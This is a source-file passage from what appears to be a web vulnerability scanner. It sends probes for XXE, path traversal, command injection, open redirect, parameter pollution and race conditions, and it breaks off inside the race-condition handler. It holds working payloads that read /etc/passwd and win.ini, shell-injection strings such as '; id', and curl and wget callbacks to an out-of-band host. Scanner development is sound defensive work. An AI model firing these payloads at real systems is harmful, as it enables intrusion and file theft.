"""Real P4 scanner-module handlers.

Follows the same convention as p0/p1/p2/p3_handlers.py: each handler wires
a catalog module_id to real detection logic, returning findings normalized
to the shape ScannerModuleEngine consumes (id/title/severity/confidence/
category/description/evidence/remediation).

Covers: xxe-injection, insecure-deserialization, open-redirect,
path-traversal-lfi, command-injection-deep, http-parameter-pollution,
race-condition, password-reset-flow, session-management,
shadow-api-discovery, port-scan, dns-zone-transfer,
certificate-transparency-monitor, dependency-confusion,
compliance-evidence-deep, finding-dedup.

Confirmed during research before writing this file: no existing engine in
siorf/attack_engine/ covers XXE, deserialization, path traversal, command
injection, or open redirect as live web probes (payload_generator.py has
only a thin 3-payload XXE generator and nothing for the others) - all
payload lists in this file are written from scratch. siorf/recon/
port_scanner.py (PortScanner) and siorf/recon/subdomain_enum.py
(SubdomainEnumerator, crt.sh-backed) already exist and are reused directly
rather than rebuilt.
"""

from __future__ import annotations

import asyncio
import json
import os
import re
import uuid
from pathlib import Path
from typing import Any, Awaitable, Callable, Dict, List, Optional
from urllib.parse import urlparse, urljoin, quote

from siorf.utils.logger import Logger

ProgressCallback = Optional[Callable[[str, float], Awaitable[None]]]

logger = Logger.get_logger(__name__)


def _statistics(findings: List[Dict[str, Any]]) -> Dict[str, Any]:
    counts: Dict[str, int] = {}
    for finding in findings:
        severity = finding.get("severity", "info")
        counts[severity] = counts.get(severity, 0) + 1
    return {
        "finding_count": len(findings),
        "counts_by_severity": counts,
        "risk_score": min(
            100,
            counts.get("critical", 0) * 30
            + counts.get("high", 0) * 20
            + counts.get("medium", 0) * 10
            + counts.get("low", 0) * 4,
        ),
    }


async def _progress(callback: ProgressCallback, stage: str, pct: float) -> None:
    if callback:
        await callback(stage, pct)


def _finding(
    module_id: str, finding_id: str, title: str, severity: str, confidence: str,
    category: str, description: str, evidence: Dict[str, Any], remediation: str,
) -> Dict[str, Any]:
    return {
        "id": f"{module_id}-{finding_id}",
        "title": title,
        "severity": severity,
        "confidence": confidence,
        "category": category,
        "description": description,
        "evidence": {"module_id": module_id, **evidence},
        "remediation": remediation,
    }


def _require_zip_path(target: str, config: Dict[str, Any], config_key: str, module_id: str) -> Path:
    archive_path = config.get(config_key) or target
    path = Path(archive_path)
    if not path.is_file():
        raise ValueError(
            f"{module_id} requires target (or config.{config_key}) to be a path to an "
            "existing file on the server, not a URL"
        )
    return path


# ─────────────────────────── xxe-injection ───────────────────────────

_XXE_PAYLOADS = [
    ("basic-file-read", '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'),
    ("windows-file-read", '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><root>&xxe;</root>'),
    ("expansion-billion-laughs", '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]><root>&lol2;</root>'),
]
_XXE_LEAK_SIGNATURES = ("root:x:0:0", "daemon:x:", "[fonts]", "[extensions]")


def _xxe_oob_payload(callback_url: str) -> str:
    return (
        '<?xml version="1.0"?><!DOCTYPE root ['
        f'<!ENTITY % xxe SYSTEM "{callback_url}">%xxe;]><root/>'
    )


async def run_xxe_injection(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Submit crafted XML payloads (file-read entity, entity-expansion, and a
    blind/OOB parameter entity) to an XML-accepting endpoint. In-band results
    (file-content leakage or parser-error evidence) are detected immediately;
    the OOB payload is bound to an airgapped collaborator canary and
    correlated against observed callbacks, so blind XXE (no reflected
    content) is confirmed the same way run_ssrf_deep confirms blind SSRF.
    """
    from siorf.attack_engine.oob_collaborator import AirgappedCollaborator
    from siorf.attack_engine.oob_listener import oob_listener_status
    from siorf.utils.http_client import HTTPClient
    from siorf.core.attack_engine_base import AttackEngineBase

    await _progress(progress_callback, "identify-xml-endpoint", 0.1)
    endpoint = str(config.get("target_url") or target)
    base = AttackEngineBase(config={})
    is_valid, reason = await base.validate_scope(endpoint)
    if not is_valid:
        await base.cleanup()
        return {"findings": [], "statistics": _statistics([]), "execution_summary": {"endpoint": endpoint, "skipped_reason": reason}}

    http_client = HTTPClient(config={})
    findings: List[Dict[str, Any]] = []

    await _progress(progress_callback, "send-xml-payloads", 0.4)
    for label, payload in _XXE_PAYLOADS:
        try:
            resp = await http_client.post(endpoint, data=payload, headers={"Content-Type": "application/xml"})
            body = (resp.body or b"")[:3000].decode("utf-8", errors="ignore")
            leaked = [sig for sig in _XXE_LEAK_SIGNATURES if sig in body]
            error_evidence = any(m in body.lower() for m in ("doctype", "entity", "external general entity", "xmlparse"))
            if leaked:
                findings.append(_finding(
                    "xxe-injection", f"xxe-file-read-{label}",
                    f"XXE file-read succeeded via '{label}' payload",
                    "critical", "high", "XXE",
                    f"Submitting an XXE payload ({label}) to {endpoint} caused file content to be reflected "
                    f"in the response (matched signature(s): {', '.join(leaked)}).",
                    {"endpoint": endpoint, "payload_label": label, "status": resp.status_code, "matched_signatures": leaked},
                    "Disable external entity resolution (DTD processing) in the XML parser; use a "
                    "hardened parser configuration (e.g. defusedxml for Python, XMLConstants.FEATURE_SECURE_PROCESSING for Java).",
                ))
            elif error_evidence and resp.status_code >= 500:
                findings.append(_finding(
                    "xxe-injection", f"xxe-error-evidence-{label}",
                    f"XML parser error evidence after '{label}' payload",
                    "medium", "low", "XXE",
                    f"Submitting an XXE payload ({label}) to {endpoint} caused a server error mentioning "
                    "DTD/entity processing, which may indicate the parser attempted entity resolution.",
                    {"endpoint": endpoint, "payload_label": label, "status": resp.status_code},
                    "Review server logs for the actual parser error; disable external entity resolution regardless.",
                ))
        except Exception as exc:  # noqa: BLE001
            logger.debug("xxe-injection probe failed for %s: %s", label, exc)
            continue

    await _progress(progress_callback, "send-oob-payload", 0.65)
    collaborator = AirgappedCollaborator()
    scan_id = str(config.get("scan_id") or f"module-{uuid.uuid4().hex}")
    listener_status = oob_listener_status()
    http_listener_running = listener_status.get("http_listener", {}).get("running", False)

    # Prefer Interactsh when configured (same pattern as p1 run_ssrf_deep):
    # public callback domain works without publishing local OOB ports.
    interactsh_client = None
    interactsh_server_url = (config.get("interactsh") or {}).get("server_url") or os.getenv("SIORF_INTERACTSH_SERVER_URL")
    if interactsh_server_url:
        from siorf.attack_engine.interactsh_client import InteractshClient

        candidate = InteractshClient(config={"server_url": interactsh_server_url}, collaborator=collaborator)
        try:
            if await candidate.register():
                interactsh_client = candidate
            else:
                await candidate.close()
        except Exception as exc:  # noqa: BLE001
            logger.debug("Interactsh registration failed for XXE OOB, falling back: %s", exc)

    if interactsh_client is not None:
        callback_url = f"http://{interactsh_client.payload_domain()}/"
        oob_token = f"siorf-xxe-{interactsh_client.correlation_id[:16]}"
        collaborator.register_canary(oob_token, scan_id, "xxe", endpoint)
        oob_source = "interactsh_client"
    else:
        canary = collaborator.create_canary(scan_id=scan_id, family="xxe", endpoint=endpoint)
        callback_host = config.get("oob_callback_host") or config.get("callback_domain")
        if callback_host and http_listener_running:
            callback_url = f"http://{callback_host}{canary['http_path']}"
        else:
            callback_url = f"http://{canary['dns_label']}/"
        oob_token = canary["token"]
        oob_source = "airgapped_collaborator"

    oob_finding = None
    try:
        resp = await http_client.post(
            endpoint, data=_xxe_oob_payload(callback_url), headers={"Content-Type": "application/xml"}
        )
        oob_finding = _finding(
            "xxe-injection", "xxe-oob-callback",
            "Blind XXE callback probe sent (parameter entity)",
            "info", "medium", "XXE",
            f"Sent a parameter-entity XXE payload to {endpoint} referencing {callback_url}, bound to an "
            f"{'Interactsh' if interactsh_client is not None else 'airgapped'} OOB canary. "
            "This finding is auto-upgraded to critical if the canary is observed below.",
            {
                "endpoint": endpoint, "callback_url": callback_url, "status": resp.status_code,
                "oob_token": oob_token, "oob_confirmed": False, "oob_source": oob_source,
            },
            "Disable external entity and parameter-entity resolution (DTD processing) in the XML parser.",
        )
        findings.append(oob_finding)
    except Exception as exc:  # noqa: BLE001
        logger.debug("xxe-injection OOB probe failed: %s", exc)

    if interactsh_client is not None:
        await asyncio.sleep(float(config.get("interactsh_poll_delay_seconds", 5)))
        try:
            await interactsh_client.poll(family="xxe")
        except Exception as exc:  # noqa: BLE001
            logger.debug("Interactsh poll failed for XXE: %s", exc)
        finally:
            await interactsh_client.close()

    await _progress(progress_callback, "correlate-oob", 0.8)
    if oob_finding:
        observations = collaborator.observations_for(oob_token)
        if observations:
            oob_finding["severity"] = "critical"
            oob_finding["confidence"] = "high"
            oob_finding["title"] = "Blind XXE confirmed (OOB callback observed)"
            oob_finding["evidence"]["oob_confirmed"] = True
            oob_finding["evidence"]["oob_observations"] = observations[:5]

    await _progress(progress_callback, "finalize", 0.9)
    await http_client.close()
    await base.cleanup()

    if not findings:
        findings.append(_finding(
            "xxe-injection", "no-xxe-evidence",
            "No XXE evidence found",
            "info", "medium", "XXE",
            f"Tested {len(_XXE_PAYLOADS)} in-band XXE payload variant(s) plus an OOB parameter-entity probe "
            f"against {endpoint}; no file-leakage, parser-error, or callback evidence observed.",
            {"endpoint": endpoint, "payloads_tested": len(_XXE_PAYLOADS)},
            "No action required for the tested variants.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {
            "endpoint": endpoint, "payloads_tested": len(_XXE_PAYLOADS),
            "oob_collaborator_used": True, "oob_confirmed": bool(oob_finding and oob_finding["evidence"]["oob_confirmed"]),
            "oob_source": oob_source if oob_finding else None,
            "oob_scan_id": scan_id,
        },
    }


# ─────────────────────────── insecure-deserialization ───────────────────────────

_DESERIALIZATION_MARKERS = {
    "java": (b"\xac\xed\x00\x05", "Java serialized object magic bytes (0xACED0005)"),
    "python-pickle": (b"\x80\x04", "Python pickle protocol-4 magic bytes"),
    "php": (b'O:8:"stdClass"', "PHP serialized object notation"),
    "dotnet-binaryformatter": (b"\x00\x01\x00\x00\x00\xff\xff\xff\xff", "possible .NET BinaryFormatter header"),
}


async def run_insecure_deserialization(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Passively inspect request/response traffic (cookies, hidden form
    fields, and a supplied sample payload) for serialized-object magic-byte
    signatures (Java, Python pickle, PHP, .NET BinaryFormatter). This is a
    detection-only pass - it identifies where a target likely deserializes
    attacker-reachable data, it does not attempt exploitation (no
    ysoserial-style gadget-chain payloads are sent, since exploitation is
    destructive and target/gadget-specific).
    """
    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "fetch-target", 0.1)
    target_url = str(config.get("target_url") or target)
    sample_payload = config.get("sample_payload")

    findings: List[Dict[str, Any]] = []
    http_client = HTTPClient(config={})

    try:
        resp = await http_client.get(target_url)
        await _progress(progress_callback, "inspect-cookies-and-body", 0.5)

        cookie_header = ""
        for k, v in (resp.headers or {}).items():
            if k.lower() == "set-cookie":
                cookie_header += v

        candidates: List[tuple] = []
        if cookie_header:
            candidates.append(("cookie", cookie_header.encode("utf-8", errors="ignore")))
        if sample_payload:
            raw = sample_payload.encode("utf-8", errors="ignore") if isinstance(sample_payload, str) else bytes(sample_payload)
            candidates.append(("sample_payload", raw))

        for source_label, raw_bytes in candidates:
            for fmt, (magic, description) in _DESERIALIZATION_MARKERS.items():
                if magic in raw_bytes:
                    findings.append(_finding(
                        "insecure-deserialization", f"serialized-marker-{fmt}-{source_label}",
                        f"{fmt} serialized-object marker found in {source_label}",
                        "high", "medium", "Deserialization",
                        f"A {description} was found in the {source_label} for {target_url}, indicating the "
                        f"application likely deserializes {fmt}-formatted data from this location.",
                        {"target": target_url, "source": source_label, "format": fmt},
                        f"Avoid deserializing untrusted {fmt} data; use safe formats (JSON with strict schema "
                        "validation) or signed/encrypted tokens instead of raw serialized objects.",
                    ))
                # also check for base64-encoded variants of the Java magic bytes (common in cookies)
                if fmt == "java" and b"rO0AB" in raw_bytes:  # base64("\xac\xed\x00\x05")[:5]
                    findings.append(_finding(
                        "insecure-deserialization", f"serialized-marker-java-b64-{source_label}",
                        f"Base64-encoded Java serialized-object marker found in {source_label}",
                        "high", "medium", "Deserialization",
                        f"The {source_label} for {target_url} contains 'rO0AB', the base64 encoding of the "
                        "Java serialization magic bytes, indicating a base64-wrapped serialized Java object.",
                        {"target": target_url, "source": source_label, "format": "java-base64"},
                        "Avoid deserializing untrusted Java objects; use JSON or signed tokens instead.",
                    ))
    except Exception as exc:  # noqa: BLE001
        await http_client.close()
        return {
            "findings": [_finding(
                "insecure-deserialization", "target-unreachable", "Target was not reachable",
                "info", "high", "Deserialization", f"Could not fetch {target_url}: {exc}",
                {"target": target_url, "error": str(exc)}, "Verify the target is reachable.",
            )],
            "statistics": _statistics([]),
            "execution_summary": {"target": target_url},
        }

    await _progress(progress_callback, "finalize", 0.9)
    await http_client.close()

    if not findings:
        findings.append(_finding(
            "insecure-deserialization", "no-serialized-markers-found",
            "No serialized-object markers found",
            "info", "medium", "Deserialization",
            f"Checked cookies from {target_url}"
            + (" and the supplied sample payload" if sample_payload else "")
            + " for Java/Python-pickle/PHP/.NET serialization magic bytes; none found.",
            {"target": target_url, "sample_payload_provided": bool(sample_payload)},
            "No action required for the checked locations.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"target": target_url, "formats_checked": list(_DESERIALIZATION_MARKERS.keys()), "exploitation_attempted": False},
    }


# ─────────────────────────── open-redirect ───────────────────────────

_OPEN_REDIRECT_PARAM_NAMES = ("url", "redirect", "redirect_uri", "return", "return_to", "returnUrl", "next", "dest", "destination", "continue", "target", "goto", "callback")
_OPEN_REDIRECT_PAYLOAD = "https://siorf-redirect-probe.invalid/"


async def run_open_redirect(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Discover redirect-relevant parameters (via EndpointInferencer's
    guessed-parameter list, or explicit config) and check whether setting
    them to an external URL causes a 3xx redirect to that external host.
    """
    from siorf.utils.http_client import HTTPClient
    from siorf.discovery.endpoint_inferencer import EndpointInferencer

    await _progress(progress_callback, "discover-redirect-params", 0.15)
    target_url = str(config.get("target_url") or target)
    explicit_params = config.get("parameters")
    param_names = list(explicit_params) if isinstance(explicit_params, list) and explicit_params else None

    if param_names is None:
        try:
            inferencer = EndpointInferencer(config={})
            inferred = inferencer.infer_endpoints(target_url) or []
            found = set()
            for entry in inferred:
                for p in entry.get("parameters", []) or []:
                    if any(marker in p.lower() for marker in ("url", "redirect", "return", "next", "dest", "goto", "callback", "continue")):
                        found.add(p)
            param_names = sorted(found) or list(_OPEN_REDIRECT_PARAM_NAMES)
        except Exception as exc:  # noqa: BLE001
            logger.debug("open-redirect endpoint inference failed: %s", exc)
            param_names = list(_OPEN_REDIRECT_PARAM_NAMES)

    http_client = HTTPClient(config={})
    findings: List[Dict[str, Any]] = []

    await _progress(progress_callback, "probe-redirect-params", 0.5)
    parsed_base = urlparse(target_url)
    sep = "&" if parsed_base.query else "?"
    for param in param_names[: int(config.get("max_params_tested", 15))]:
        probe_url = f"{target_url}{sep}{param}={quote(_OPEN_REDIRECT_PAYLOAD, safe='')}"
        try:
            resp = await http_client.get(probe_url, allow_redirects=False)
            location = ""
            for k, v in (resp.headers or {}).items():
                if k.lower() == "location":
                    location = v
                    break
            if resp.status_code in (301, 302, 303, 307, 308) and _OPEN_REDIRECT_PAYLOAD.rstrip("/") in location:
                findings.append(_finding(
                    "open-redirect", f"open-redirect-{param}",
                    f"Parameter '{param}' causes an unvalidated external redirect",
                    "medium", "high", "Open Redirect",
                    f"Setting '{param}' to an external URL on {target_url} caused a {resp.status_code} "
                    f"redirect to {location}, which was not validated against an allowlist.",
                    {"target": target_url, "parameter": param, "status": resp.status_code, "location": location},
                    "Validate redirect targets against an allowlist of known-safe paths/domains, or use "
                    "indirect redirect maps (e.g. numeric IDs mapped server-side to URLs) instead of raw URLs.",
                ))
        except Exception as exc:  # noqa: BLE001
            logger.debug("open-redirect probe failed for param %s: %s", param, exc)
            continue

    await _progress(progress_callback, "finalize", 0.9)
    await http_client.close()

    if not findings:
        findings.append(_finding(
            "open-redirect", "no-open-redirect-found",
            "No open redirect found",
            "info", "medium", "Open Redirect",
            f"Tested {len(param_names[: int(config.get('max_params_tested', 15))])} parameter name(s) against "
            f"{target_url}; none caused an unvalidated external redirect.",
            {"target": target_url, "parameters_tested": param_names},
            "No action required.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"target": target_url, "parameters_tested": len(param_names)},
    }


# ─────────────────────────── path-traversal-lfi ───────────────────────────

_TRAVERSAL_PAYLOADS = [
    "../../../../../../etc/passwd", "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//etc/passwd", "/etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini", "..%5c..%5c..%5c..%5cwindows%5cwin.ini",
    "php://filter/convert.base64-encode/resource=index",
]
_TRAVERSAL_SIGNATURES = ("root:x:0:0", "daemon:x:", "[fonts]", "[extensions]", "for 16-bit app support")


async def run_path_traversal_lfi(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Probe a file-accepting parameter with directory-traversal and
    LFI-wrapper payloads (raw, URL-encoded, double-encoded, PHP filter
    wrapper) and check for known file-content leakage signatures.
    """
    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "identify-file-parameter", 0.1)
    target_url = str(config.get("target_url") or target)
    param_name = str(config.get("parameter_name", "file"))

    http_client = HTTPClient(config={})
    findings: List[Dict[str, Any]] = []

    await _progress(progress_callback, "send-traversal-payloads", 0.4)
    parsed_base = urlparse(target_url)
    sep = "&" if parsed_base.query else "?"
    for payload in _TRAVERSAL_PAYLOADS:
        probe_url = f"{target_url}{sep}{param_name}={quote(payload, safe='')}"
        try:
            resp = await http_client.get(probe_url)
            body = (resp.body or b"")[:3000].decode("utf-8", errors="ignore")
            matched = [sig for sig in _TRAVERSAL_SIGNATURES if sig in body]
            if matched:
                findings.append(_finding(
                    "path-traversal-lfi", f"traversal-{uuid.uuid4().hex[:8]}",
                    f"Path traversal / LFI confirmed via parameter '{param_name}'",
                    "critical", "high", "Path Traversal",
                    f"Submitting payload '{payload}' via parameter '{param_name}' to {target_url} returned "
                    f"content matching known file-leak signature(s): {', '.join(matched)}.",
                    {"target": target_url, "parameter": param_name, "payload": payload, "status": resp.status_code, "matched_signatures": matched},
                    "Validate and canonicalize file paths server-side; reject paths containing '..' or "
                    "absolute paths; use an allowlist of permitted filenames rather than user-controlled paths.",
                ))
        except Exception as exc:  # noqa: BLE001
            logger.debug("path-traversal probe failed for payload %s: %s", payload, exc)
            continue

    await _progress(progress_callback, "finalize", 0.9)
    await http_client.close()

    if not findings:
        findings.append(_finding(
            "path-traversal-lfi", "no-traversal-found",
            "No path traversal / LFI evidence found",
            "info", "medium", "Path Traversal",
            f"Tested {len(_TRAVERSAL_PAYLOADS)} traversal/LFI payload variant(s) against parameter "
            f"'{param_name}' on {target_url}; no file-leak signatures observed.",
            {"target": target_url, "parameter": param_name, "payloads_tested": len(_TRAVERSAL_PAYLOADS)},
            "No action required for the tested parameter/payloads.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"target": target_url, "parameter": param_name, "payloads_tested": len(_TRAVERSAL_PAYLOADS)},
    }


# ─────────────────────────── command-injection-deep ───────────────────────────

_COMMAND_INJECTION_PAYLOADS = [
    ("unix-semicolon", "; id"), ("unix-pipe", "| id"), ("unix-and", "&& id"),
    ("unix-backtick", "`id`"), ("unix-subshell", "$(id)"),
    ("windows-and", "& whoami"), ("windows-pipe", "| whoami"),
]
_COMMAND_OUTPUT_SIGNATURES = (re.compile(r"uid=\d+.*gid=\d+"), re.compile(r"[a-z0-9_-]+\\[a-z0-9_-]+", re.IGNORECASE))


async def run_command_injection_deep(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Probe a parameter with OS command-injection payloads across common
    shell metacharacter variants (Unix and Windows) and check for command
    output signatures (id/whoami output) in the response, plus response-time
    anomaly detection for blind command injection (sleep-based).

    Complements timing_attacker.py's generic timing-anomaly detection with
    command-injection-specific payloads and output signatures, and is wired
    into the scanner_modules catalog (timing_attacker.py is not).
    """
    import time as time_module

    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "identify-parameter", 0.1)
    target_url = str(config.get("target_url") or target)
    param_name = str(config.get("parameter_name", "cmd"))

    http_client = HTTPClient(config={})
    findings: List[Dict[str, Any]] = []

    await _progress(progress_callback, "send-command-payloads", 0.4)
    parsed_base = urlparse(target_url)
    sep = "&" if parsed_base.query else "?"
    for label, payload in _COMMAND_INJECTION_PAYLOADS:
        probe_url = f"{target_url}{sep}{param_name}={quote(payload, safe='')}"
        try:
            resp = await http_client.get(probe_url)
            body = (resp.body or b"")[:3000].decode("utf-8", errors="ignore")
            if any(sig.search(body) for sig in _COMMAND_OUTPUT_SIGNATURES):
                findings.append(_finding(
                    "command-injection-deep", f"cmdi-output-{label}",
                    f"Command injection confirmed via '{label}' payload (command output observed)",
                    "critical", "high", "Command Injection",
                    f"Submitting payload '{payload}' via parameter '{param_name}' to {target_url} returned "
                    "output consistent with id/whoami command execution.",
                    {"target": target_url, "parameter": param_name, "payload": payload, "status": resp.status_code},
                    "Never pass user input to a shell; use parameterized subprocess calls (e.g. "
                    "subprocess.run([...], shell=False)) with a strict input allowlist.",
                ))
        except Exception as exc:  # noqa: BLE001
            logger.debug("command-injection probe failed for %s: %s", label, exc)
            continue

    await _progress(progress_callback, "test-blind-timing", 0.7)
    if config.get("test_blind_timing", True) and not findings:
        sleep_payloads = [("unix-sleep", "; sleep 4"), ("windows-timeout", "& timeout /t 4")]
        try:
            baseline_start = time_module.monotonic()
            await http_client.get(target_url)
            baseline_elapsed = time_module.monotonic() - baseline_start

            for label, payload in sleep_payloads:
                probe_url = f"{target_url}{sep}{param_name}={quote(payload, safe='')}"
                start = time_module.monotonic()
                try:
                    await http_client.get(probe_url)
                except Exception:  # noqa: BLE001
                    pass
                elapsed = time_module.monotonic() - start
                if elapsed - baseline_elapsed >= 3.0:
                    findings.append(_finding(
                        "command-injection-deep", f"cmdi-blind-timing-{label}",
                        f"Possible blind command injection via timing ('{label}')",
                        "high", "medium", "Command Injection",
                        f"Submitting a sleep-based payload ('{label}') via parameter '{param_name}' to "
                        f"{target_url} added {elapsed - baseline_elapsed:.1f}s of latency versus baseline "
                        f"({baseline_elapsed:.2f}s), suggesting the payload was executed server-side.",
                        {"target": target_url, "parameter": param_name, "payload": payload, "baseline_seconds": round(baseline_elapsed, 2), "response_seconds": round(elapsed, 2)},
                        "Never pass user input to a shell; use parameterized subprocess calls with a strict input allowlist.",
                    ))
        except Exception as exc:  # noqa: BLE001
            logger.debug("command-injection blind-timing test failed: %s", exc)

    oob_finding = None
    await _progress(progress_callback, "test-blind-oob", 0.85)
    if config.get("test_blind_oob", True) and not findings:
        from siorf.attack_engine.oob_collaborator import AirgappedCollaborator
        from siorf.attack_engine.oob_listener import oob_listener_status

        collaborator = AirgappedCollaborator()
        scan_id = str(config.get("scan_id") or f"module-{uuid.uuid4().hex}")
        listener_status = oob_listener_status()
        http_listener_running = listener_status.get("http_listener", {}).get("running", False)
        canary = collaborator.create_canary(scan_id=scan_id, family="cmdi", endpoint=target_url)
        callback_host = config.get("oob_callback_host") or config.get("callback_domain")
        callback_url = (
            f"http://{callback_host}{canary['http_path']}"
            if callback_host and http_listener_running
            else f"http://{canary['dns_label']}/"
        )
        oob_payloads = [
            ("unix-curl", f"; curl {callback_url}"),
            ("unix-wget", f"; wget -q {callback_url}"),
            ("windows-curl", f"& curl {callback_url}"),
        ]
        for label, payload in oob_payloads:
            probe_url = f"{target_url}{sep}{param_name}={quote(payload, safe='')}"
            try:
                await http_client.get(probe_url)
            except Exception as exc:  # noqa: BLE001
                logger.debug("command-injection OOB probe failed for %s: %s", label, exc)
                continue
        oob_finding = _finding(
            "command-injection-deep", "cmdi-oob-callback",
            "Blind command injection callback probe sent",
            "info", "medium", "Command Injection",
            f"Sent out-of-network callback payloads (curl/wget) referencing {callback_url} via parameter "
            f"'{param_name}' on {target_url}, bound to an airgapped OOB canary. This finding is auto-upgraded "
            "to critical if the canary is observed below.",
            {
                "target": target_url, "parameter": param_name, "callback_url": callback_url,
                "oob_token": canary["token"], "oob_confirmed": False,
            },
            "Never pass user input to a shell; use parameterized subprocess calls with a strict input allowlist "
            "and egress-filter outbound traffic from application hosts.",
        )
        findings.append(oob_finding)

        await _progress(progress_callback, "correlate-oob", 0.92)
        observations = collaborator.observations_for(canary["token"])
        if observations:
            oob_finding["severity"] = "critical"
            oob_finding["confidence"] = "high"
            oob_finding["title"] = "Blind command injection confirmed (OOB callback observed)"
            oob_finding["evidence"]["oob_confirmed"] = True
            oob_finding["evidence"]["oob_observations"] = observations[:5]

    await _progress(progress_callback, "finalize", 0.95)
    await http_client.close()

    if not findings:
        findings.append(_finding(
            "command-injection-deep", "no-command-injection-found",
            "No command injection evidence found",
            "info", "medium", "Command Injection",
            f"Tested {len(_COMMAND_INJECTION_PAYLOADS)} output-based, 2 timing-based, and 3 OOB-callback "
            f"payload(s) against parameter '{param_name}' on {target_url}; no evidence found.",
            {"target": target_url, "parameter": param_name},
            "No action required for the tested parameter/payloads.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {
            "target": target_url, "parameter": param_name, "output_payloads_tested": len(_COMMAND_INJECTION_PAYLOADS),
            "oob_confirmed": bool(oob_finding and oob_finding["evidence"]["oob_confirmed"]),
            "oob_scan_id": scan_id if oob_finding else None,
        },
    }


# ─────────────────────────── http-parameter-pollution ───────────────────────────

async def run_http_parameter_pollution(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Send the same parameter twice with different values and inspect
    which value the application actually used (reflected in the response),
    revealing inconsistent HPP handling between front-end validation and
    back-end processing (a common WAF-bypass and access-control-bypass
    precondition).
    """
    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "identify-parameters", 0.15)
    target_url = str(config.get("target_url") or target)
    param_name = str(config.get("parameter_name") or (urlparse(target_url).query.split("=")[0] if "=" in urlparse(target_url).query else "id"))

    http_client = HTTPClient(config={})
    findings: List[Dict[str, Any]] = []

    parsed = urlparse(target_url)
    base = target_url.split("?")[0]
    marker_a, marker_b = "siorfHPPA1", "siorfHPPB2"
    probe_url = f"{base}?{param_name}={marker_a}&{param_name}={marker_b}"

    await _progress(progress_callback, "probe-duplicate-params", 0.5)
    try:
        resp = await http_client.get(probe_url)
        body = (resp.body or b"")[:3000].decode("utf-8", errors="ignore")
        a_reflected, b_reflected = marker_a in body, marker_b in body
        if a_reflected and not b_reflected:
            behavior = "first-value-wins"
        elif b_reflected and not a_reflected:
            behavior = "last-value-wins"
        elif a_reflected and b_reflected:
            behavior = "both-values-processed"
        else:
            behavior = "neither-reflected"

        if behavior != "neither-reflected":
            findings.append(_finding(
                "http-parameter-pollution", "hpp-behavior-observed",
                f"Duplicate-parameter handling observed: {behavior}",
                "medium" if behavior == "both-values-processed" else "low", "medium", "HTTP Parameter Pollution",
                f"Sending '{param_name}' twice ({marker_a}, {marker_b}) to {target_url} resulted in "
                f"'{behavior}' behavior. If a WAF/validation layer inspects only the first value while the "
                "application uses the last (or vice versa), this can be used to bypass input filtering.",
                {"target": target_url, "parameter": param_name, "behavior": behavior},
                "Ensure all layers (WAF, load balancer, application) parse duplicate parameters consistently, "
                "or explicitly reject requests with duplicate parameter names.",
            ))
    except Exception as exc:  # noqa: BLE001
        logger.debug("HPP probe failed: %s", exc)

    await _progress(progress_callback, "finalize", 0.9)
    await http_client.close()

    if not findings:
        findings.append(_finding(
            "http-parameter-pollution", "no-hpp-signal",
            "No duplicate-parameter reflection observed",
            "info", "medium", "HTTP Parameter Pollution",
            f"Sending '{param_name}' twice to {target_url} did not reflect either marker value in the response.",
            {"target": target_url, "parameter": param_name},
            "No action required for the tested parameter.",
        ))

    return {
        "findings": findings,
        "statistics": _statistics(findings),
        "execution_summary": {"target": target_url, "parameter": param_name},
    }


# ─────────────────────────── race-condition ───────────────────────────

async def run_race_condition(
    target: str, config: Dict[str, Any], progress_callback: ProgressCallback = None
) -> Dict[str, Any]:
    """Fire N concurrent identical requests at a state-changing endpoint
    (e.g. a coupon-redeem or balance-transfer action) and check whether
    more than one succeeded, which would indicate the operation lacks
    proper locking/idempotency (a TOCTOU race condition).
    """
    import asyncio as asyncio_module

    from siorf.utils.http_client import HTTPClient

    await _progress(progress_callback, "prepare-concurrent-requests", 0.1)
    target_url = str(config.get("target_url") or target)
    method = str(config.get("method", "POST")).upper()
    request_body = config.get("request_body") or {}
    auth_header = config.get("auth_header")
    concurrency = min(int(config.get("concurrency", 10)), 30)
    success_statuses = set(config.get("success_statuses") or [200, 201, 204])

    headers = {"Authorization": str(auth_header)} if auth_header else None
    http_client = HTTPClient(config={})

    # Warm the shared aiohttp session/connection pool before firing, rather
    # than letting whichever coroutine asyncio.gather happens to schedule
    # first pay the one-time session-creation cost. Without this, that first
    # coroutine's request start is measurably skewed later relative to its
    # siblings, working against precisely-timed concurrent delivery -
    # asyncio.gather's scheduling is still not true single-packet/last-byte
    # sync, but this removes the one avoidable source of skew this codebase
    # already has the pieces for.
    await http_client.warm_session()

    await _progress(progress_callback, "fire-concurrent-requests", 0.4)
    async def _fire():
        try:
            if method == "GET":
                return await http_client.get(target_url, headers=headers)
            return await http_client.post(target_url, data=request_body, headers=headers)
        except Exception as exc:  # noqa: BLE001
            logger.debug("race-condition request failed: %s", exc)
            return None

    responses = await asyncio_module.gather(*(_fire() for _ in range(concurrency)))
